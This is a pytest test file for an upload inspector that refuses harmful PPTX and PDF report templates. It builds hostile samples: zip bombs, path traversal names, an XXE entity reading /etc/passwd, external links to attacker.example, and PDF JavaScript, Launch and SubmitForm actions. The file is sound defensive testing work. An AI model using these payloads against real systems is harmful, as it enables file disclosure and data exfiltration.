"""Stage 1 of the report template check (``mapi_runner.template_inspect``): the standard
library only, on the bytes of the upload. Every harmful or broken file of the corpus is
refused with its code and a plain sentence; a clean file passes."""

from __future__ import annotations

import ast
import hashlib
import sys
import zipfile
from pathlib import Path

import pytest
from mapi_runner import template_inspect
from mapi_runner.template_inspect import inspect_template, inspect_template_bytes, sniff_format
from mapi_spec.reports import TemplateLimits, template_refusal
from test_report_corpus import (
    MACRO_PRESENTATION,
    OLE_MAGIC,
    TEMPLATE_TYPE,
    base_parts,
    content_types,
    encrypted_flag,
    make_zip,
    pdf,
    pdf_with_object_stream,
    pptx,
    rels,
    zip_with_two_entries_named,
    zip_with_zip64_entry,
)

pytestmark = pytest.mark.unit

MIB = 1024 * 1024
SLIDE_RELS = "ppt/slides/_rels/slide1.xml.rels"


def _codes(data: bytes, fmt: str = "pptx", **limits: int) -> set[str]:
    found = inspect_template_bytes(data, fmt=fmt, limits=TemplateLimits(**limits))  # type: ignore[arg-type]
    for problem in found.problems:
        assert problem.message == template_refusal(problem.code, TemplateLimits(**limits))
    assert found.ok == (not found.problems)
    return {p.code for p in found.problems}


# ------------------------------------------------------------------------------ clean files


def test_a_clean_package_passes() -> None:
    data = pptx()
    found = inspect_template_bytes(data, fmt="pptx")
    assert found.ok and found.problems == ()
    assert found.format == "pptx" and found.members == 4
    assert found.size_bytes == len(data)
    assert found.sha256 == "sha256:" + hashlib.sha256(data).hexdigest()
    assert found.uncompressed_bytes == sum(len(v) for v in base_parts().values())


def test_a_clean_pdf_passes() -> None:
    found = inspect_template_bytes(pdf(3), fmt="pdf")
    assert found.ok and found.pages == 3


def test_the_file_is_read_from_a_path(tmp_path: Path) -> None:
    path = tmp_path / "t.pptx"
    path.write_bytes(pptx())
    assert inspect_template(path, fmt="pptx").ok
    big = inspect_template(path, fmt="pptx", limits=TemplateLimits(max_bytes=100))
    assert [p.code for p in big.problems] == ["file_too_large"]
    assert big.sha256.startswith("sha256:")  # hashed in pieces, never held whole


def test_sniff_format(tmp_path: Path) -> None:
    for name, data, fmt in (("a", pptx(), "pptx"), ("b", pdf(), "pdf"), ("c", b"hello", None)):
        (tmp_path / name).write_bytes(data)
        assert sniff_format(tmp_path / name) == fmt


def test_the_stored_sha256_must_match() -> None:
    data = pptx()
    good = "sha256:" + hashlib.sha256(data).hexdigest()
    assert inspect_template_bytes(data, fmt="pptx", expected_sha256=good).ok
    bad = inspect_template_bytes(data, fmt="pptx", expected_sha256="sha256:" + "0" * 64)
    assert [p.code for p in bad.problems] == ["sha_mismatch"]


def test_a_http_hyperlink_is_the_only_external_target_allowed() -> None:
    ok = rels(("hyperlink", "https://example.com/report", "External"))
    assert _codes(pptx({SLIDE_RELS: ok})) == set()


# -------------------------------------------------------------------- the archive (design 3)


def test_zip_bomb() -> None:
    bomb = pptx({"ppt/media/image1.png": b"\x00" * (5 * MIB)})
    assert "compression_ratio" in _codes(bomb)
    assert "expands_too_much" in _codes(bomb, max_uncompressed=MIB)
    assert "part_too_large" in _codes(bomb, max_member=MIB)


def test_overlapping_entries_are_refused() -> None:
    # two central directory records that point at one local entry (how a small file is made
    # to unpack into a very large one)
    data = bytearray(pptx({"ppt/a.bin": b"abc" * 100, "ppt/b.bin": b"abc" * 100}))
    cd = data.index(b"PK\x01\x02")
    records = []
    pos = cd
    while data[pos : pos + 4] == b"PK\x01\x02":
        n, m, k = (int.from_bytes(data[pos + o : pos + o + 2], "little") for o in (28, 30, 32))
        records.append(pos)
        pos += 46 + n + m + k
    a, b = records[-2], records[-1]
    data[b + 42 : b + 46] = data[a + 42 : a + 46]  # b's local header offset := a's
    assert "zip_structure" in _codes(bytes(data))


def test_archive_limits_and_structure() -> None:
    assert _codes(pptx(), max_bytes=100) == {"file_too_large"}
    assert _codes(pptx(), max_members=3) == {"too_many_files"}
    assert _codes(b"\x00" * 2000) == {"not_a_zip"}
    assert _codes(OLE_MAGIC + b"\x00" * 2000) == {"not_a_zip"}  # an old .ppt file
    assert _codes(pdf()) == {"wrong_format"}
    assert "zip64" in _codes(zip_with_zip64_entry())
    assert "duplicate_name" in _codes(zip_with_two_entries_named("ppt/x.xml"))
    assert "case_collision" in _codes(pptx({"ppt/Media/a.png": b"1", "ppt/media/A.png": b"2"}))
    assert "encrypted" in _codes(encrypted_flag(pptx(), "ppt/presentation.xml"))
    assert "compression_method" in _codes(make_zip(base_parts(), method=zipfile.ZIP_BZIP2))
    assert "zip_structure" in _codes(pptx() + b"trailing bytes after the archive")
    assert "zip_structure" in _codes(b"MZ leading bytes" + pptx())


@pytest.mark.parametrize(
    "name", ["../evil.xml", "/etc/passwd", "ppt/../../x.xml", "ppt\\x.xml", "C:/x.xml", "a//b.xml"]
)
def test_path_traversal(name: str) -> None:
    assert "path_unsafe" in _codes(pptx({name: b"<a/>"}))


def test_a_relationship_cannot_point_outside_the_package() -> None:
    out = rels(("image", "../../../etc/passwd", None))
    assert "path_unsafe" in _codes(pptx({SLIDE_RELS: out}))


def test_a_link_member_is_refused() -> None:
    import io

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, data in base_parts().items():
            zf.writestr(name, data)
        link = zipfile.ZipInfo("ppt/link")
        link.external_attr = 0o120777 << 16
        zf.writestr(link, "/etc/passwd")
    assert "special_member" in _codes(buf.getvalue())


def test_nested_archive() -> None:
    inner = make_zip({"a.txt": b"x"})
    assert "nested_archive" in _codes(pptx({"ppt/media/image1.png": inner}))
    assert "nested_archive" in _codes(pptx({"ppt/media/data.zip": b"not really"}))


# ------------------------------------------------------------------ what the package holds


def test_macro_enabled_and_other_file_kinds() -> None:
    assert _codes(pptx(types=content_types(MACRO_PRESENTATION))) == {"macro_enabled"}
    assert _codes(pptx(types=content_types(TEMPLATE_TYPE))) == {"not_a_presentation"}
    no_main = rels(("extended-properties", "docProps/app.xml", None))
    assert "not_a_presentation" in _codes(pptx(root_rels=no_main))


def test_vba_project() -> None:
    assert "macro_project" in _codes(pptx({"ppt/vbaProject.bin": b"\x00" * 64}))
    assert "macro_project" in _codes(pptx({"ppt/VBAPROJECT.BIN": b"\x00" * 64}))
    by_rel = rels(("vbaProject", "macros.dat", None))
    assert "macro_project" in _codes(pptx(presentation_rels=by_rel))


def test_ole_embedding() -> None:
    assert "embedded_object" in _codes(pptx({"ppt/embeddings/oleObject1.bin": b"\x00" * 64}))
    # the same content under an innocent name is found by its first bytes
    assert "embedded_object" in _codes(pptx({"ppt/media/image1.png": OLE_MAGIC + b"\x00" * 64}))
    by_rel = rels(("oleObject", "../media/image1.png", None))
    assert "embedded_object" in _codes(pptx({SLIDE_RELS: by_rel}))
    typed = content_types(
        extra='<Override PartName="/ppt/x.dat" '
        'ContentType="application/vnd.openxmlformats-officedocument.oleObject"/>'
    )
    assert "embedded_object" in _codes(pptx({"ppt/x.dat": b"1"}, types=typed))


def test_activex_custom_ui_audio_and_video() -> None:
    assert "activex_control" in _codes(pptx({"ppt/activeX/activeX1.xml": b"<a/>"}))
    assert "custom_ui" in _codes(pptx({"customUI/customUI.xml": b"<a/>"}))
    assert "audio_video" in _codes(pptx({"ppt/media/media1.mp4": b"\x00" * 64}))
    assert "audio_video" in _codes(pptx({"ppt/media/sound.WAV": b"\x00" * 64}))
    by_rel = rels(("video", "../media/clip.dat", None))
    assert "audio_video" in _codes(pptx({SLIDE_RELS: by_rel}))


@pytest.mark.parametrize(
    "rel",
    [
        ("image", "https://attacker.example/pixel.png", "External"),
        ("image", "file:///etc/passwd", "External"),
        ("hyperlink", "file:///C:/Windows/system32/calc.exe", "External"),
        ("hyperlink", "javascript:alert(1)", "External"),
        ("oleObject", "\\\\attacker.example\\share\\x.xlsx", "External"),
        ("slideMaster", "http://attacker.example/master.xml", "external"),
    ],
)
def test_external_relationship(rel: tuple[str, str, str]) -> None:
    assert "external_link" in _codes(pptx({SLIDE_RELS: rels(rel)}))


# ------------------------------------------------------------------------------- XML parts

_DOCTYPE = b'<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>'
_ENTITY = b'<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY l2 "&lol;&lol;">]><a/>'


@pytest.mark.parametrize(
    ("part", "code"),
    [
        (_DOCTYPE, "xml_doctype"),
        (_ENTITY, "xml_doctype"),
        ('<?xml version="1.0" encoding="UTF-16"?><a/>'.encode("utf-16"), "xml_encoding"),
        ("<a/>".encode("utf-16-le"), "xml_encoding"),  # no byte order mark
        ("<a/>".encode("utf-32"), "xml_encoding"),
        (b'<?xml version="1.0" encoding="ISO-8859-1"?><a>\xe9</a>', "xml_encoding"),
        (b'<?xml version="1.0" encoding="UTF-7"?><a>+ADw-!DOCTYPE</a>', "xml_encoding"),
        (b'<?xml version="1.0" encoding="UTF-8"?><a>\xff\xfe</a>', "xml_encoding"),
    ],
)
def test_xml_parts(part: bytes, code: str) -> None:
    assert _codes(pptx({"ppt/slideLayouts/slideLayout1.xml": part})) == {code}
    assert code in _codes(pptx({"ppt/slides/_rels/slide1.xml.rels": part}))


def test_an_xml_part_is_known_by_its_content_type_and_its_first_bytes_too() -> None:
    """python-pptx parses a part as XML by its content type, whatever its name is."""
    layout = "application/vnd.openxmlformats-officedocument.presentationml.slideLayout+xml"
    typed = content_types(
        extra=f'<Override PartName="/ppt/slideLayouts/layout.bin" ContentType="{layout}"/>'
    )
    assert _codes(pptx({"ppt/slideLayouts/layout.bin": _DOCTYPE}, types=typed)) == {"xml_doctype"}
    by_default = content_types(extra=f'<Default Extension="dat" ContentType="{layout}"/>')
    utf16 = '<?xml version="1.0" encoding="UTF-16"?><a/>'.encode("utf-16")
    assert _codes(pptx({"ppt/x.dat": utf16}, types=by_default)) == {"xml_encoding"}
    # no XML name and no XML type, but it starts as an XML document
    assert _codes(pptx({"ppt/media/notes.dat": _ENTITY})) == {"xml_doctype"}
    assert _codes(pptx({"ppt/media/notes.dat": b"\xef\xbb\xbf  " + _DOCTYPE})) == {"xml_doctype"}
    big = b'<?xml version="1.0"?><a>' + b"x" * 5000 + b"</a>"
    assert _codes(pptx({"ppt/media/notes.dat": big}), max_xml_part=1000) == {"xml_too_large"}
    assert _codes(pptx({"ppt/media/notes.dat": b"plain data, not XML"})) == set()


def test_xml_size_and_form() -> None:
    big = b"<a>" + b"x" * 5000 + b"</a>"
    assert _codes(pptx({"ppt/slides/slide1.xml": big}), max_xml_part=1000) == {"xml_too_large"}
    assert "xml_malformed" in _codes(pptx(types=b"<Types><unclosed></Types>"))
    assert "xml_malformed" in _codes(pptx({SLIDE_RELS: b"<Relationships>"}))
    with_bom = b"\xef\xbb\xbf" + base_parts()["ppt/presentation.xml"]
    assert _codes(pptx(presentation=with_bom)) == set()


# ------------------------------------------------------------------------------------ PDF


def _pdf_codes(data: bytes, **limits: int) -> set[str]:
    return _codes(data, "pdf", **limits)


def test_pdf_header_and_size() -> None:
    assert _pdf_codes(b"hello world") == {"not_a_pdf"}
    assert _pdf_codes(pptx()) == {"wrong_format"}
    assert _pdf_codes(pdf(), max_bytes=100) == {"file_too_large"}


@pytest.mark.parametrize(
    ("kwargs", "code"),
    [
        ({"catalog_extra": "/Names << /JavaScript 50 0 R >>",
          "extra_objects": {50: "<< /Names [(a) 51 0 R] >>",
                            51: "<< /S /JavaScript /JS (app.alert(1)) >>"}},
         "pdf_active_content"),
        ({"catalog_extra": "/OpenAction 50 0 R",
          "extra_objects": {50: "<< /S /URI /URI (https://attacker.example) >>"}},
         "pdf_active_content"),
        ({"catalog_extra": "/OpenAction << /S /Launch /F (calc.exe) >>"}, "pdf_active_content"),
        ({"page_extra": "/AA << /O << /S /GoToR /F (other.pdf) >> >>"}, "pdf_active_content"),
        ({"extra_objects": {50: "<< /S /SubmitForm /F (https://attacker.example) >>"}},
         "pdf_active_content"),
        ({"catalog_extra": "/Names << /EmbeddedFiles << /Names [(x.exe) 50 0 R] >> >>",
          "extra_objects": {50: "<< /Type /Filespec /F (x.exe) >>"}},
         "pdf_embedded_file"),
        ({"extra_objects": {50: "<< /Type /Annot /Subtype /RichMedia >>"}}, "pdf_embedded_file"),
        ({"catalog_extra": "/AcroForm << /XFA 50 0 R >>", "extra_objects": {50: "<< >>"}},
         "pdf_form"),
        ({"trailer_extra": "/Encrypt 50 0 R",
          "extra_objects": {50: "<< /Filter /Standard /V 1 /R 2 /O (x) /U (y) /P -44 >>"}},
         "pdf_encrypted"),
        # a name written with hex escapes is the same name
        ({"catalog_extra": "/Open#41ction << /S /J#61vaScript /J#53 (x) >>"},
         "pdf_active_content"),
    ],
)  # fmt: skip
def test_pdf_active_content(kwargs: dict[str, object], code: str) -> None:
    assert code in _pdf_codes(pdf(**kwargs))  # type: ignore[arg-type]


def test_pdf_names_inside_a_compressed_object_stream_are_found() -> None:
    hidden = pdf_with_object_stream("<< /S /JavaScript /JS (app.alert(1)) >>")
    assert b"JavaScript" not in hidden  # a scan of the raw bytes would miss it
    assert "pdf_active_content" in _pdf_codes(hidden)
    assert _pdf_codes(pdf_with_object_stream("<< /Kind /Harmless >>")) == set()
    odd = hidden.replace(b"/Filter /FlateDecode", b"/Filter /LZWDecode  ")
    assert "pdf_structure" in _pdf_codes(odd)  # an object stream we cannot read is refused


def test_pdf_bytes_inside_a_picture_are_not_names() -> None:
    picture = "<< /Type /XObject /Subtype /Image /Length 12 >>\nstream\n/AA /JS /XFA\nendstream"
    assert _pdf_codes(pdf(extra_objects={50: picture})) == set()


def test_pdf_truncated_xref() -> None:
    whole = pdf(2)
    assert "pdf_structure" in _pdf_codes(whole[: whole.index(b"xref\n") + 20])
    assert "pdf_structure" in _pdf_codes(whole[: whole.index(b"trailer")])
    assert "pdf_structure" in _pdf_codes(whole.replace(b"%%EOF", b""))
    far = whole[: whole.rindex(b"startxref")] + b"startxref\n99999999\n%%EOF\n"
    assert "pdf_structure" in _pdf_codes(far)
    lost = whole[: whole.rindex(b"startxref")] + b"startxref\n20\n%%EOF\n"
    assert "pdf_structure" in _pdf_codes(lost)  # the offset is not a cross-reference table


def test_pdf_pages() -> None:
    assert _pdf_codes(pdf(10)) == set()
    assert _pdf_codes(pdf(11)) == {"pdf_page_count"}
    assert _pdf_codes(pdf(4), max_pdf_pages=3) == {"pdf_page_count"}
    assert _pdf_codes(pdf(0)) == {"pdf_page_count"}
    assert _pdf_codes(pdf(sizes=[(960, 540), (612, 792)])) == {"pdf_page_size"}
    assert _pdf_codes(pdf(size=(10, 10))) == {"pdf_page_size"}
    assert _pdf_codes(pdf(sizes=[(612, 792), (612.2, 792.1)])) == set()  # rounding only


# ------------------------------------------------------------------------- module contract


def test_the_module_imports_only_the_standard_library_and_mapi_spec() -> None:
    tree = ast.parse(Path(template_inspect.__file__).read_text("utf-8"))
    roots: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            roots.update(alias.name.split(".")[0] for alias in node.names)
        elif isinstance(node, ast.ImportFrom) and node.module and node.level == 0:
            roots.add(node.module.split(".")[0])
    third_party = roots - set(sys.stdlib_module_names) - {"mapi_spec", "__future__"}
    assert third_party == set()


def test_every_problem_has_a_code_and_a_sentence_a_person_can_act_on() -> None:
    found = inspect_template_bytes(
        pptx({"ppt/vbaProject.bin": b"x", "ppt/media/a.mp4": b"y"}), fmt="pptx"
    )
    assert not found.ok and len(found.problems) == 2
    for problem in found.problems:
        assert problem.path in ("ppt/vbaProject.bin", "ppt/media/a.mp4")
        assert problem.message.endswith(".") and len(problem.message) > 40
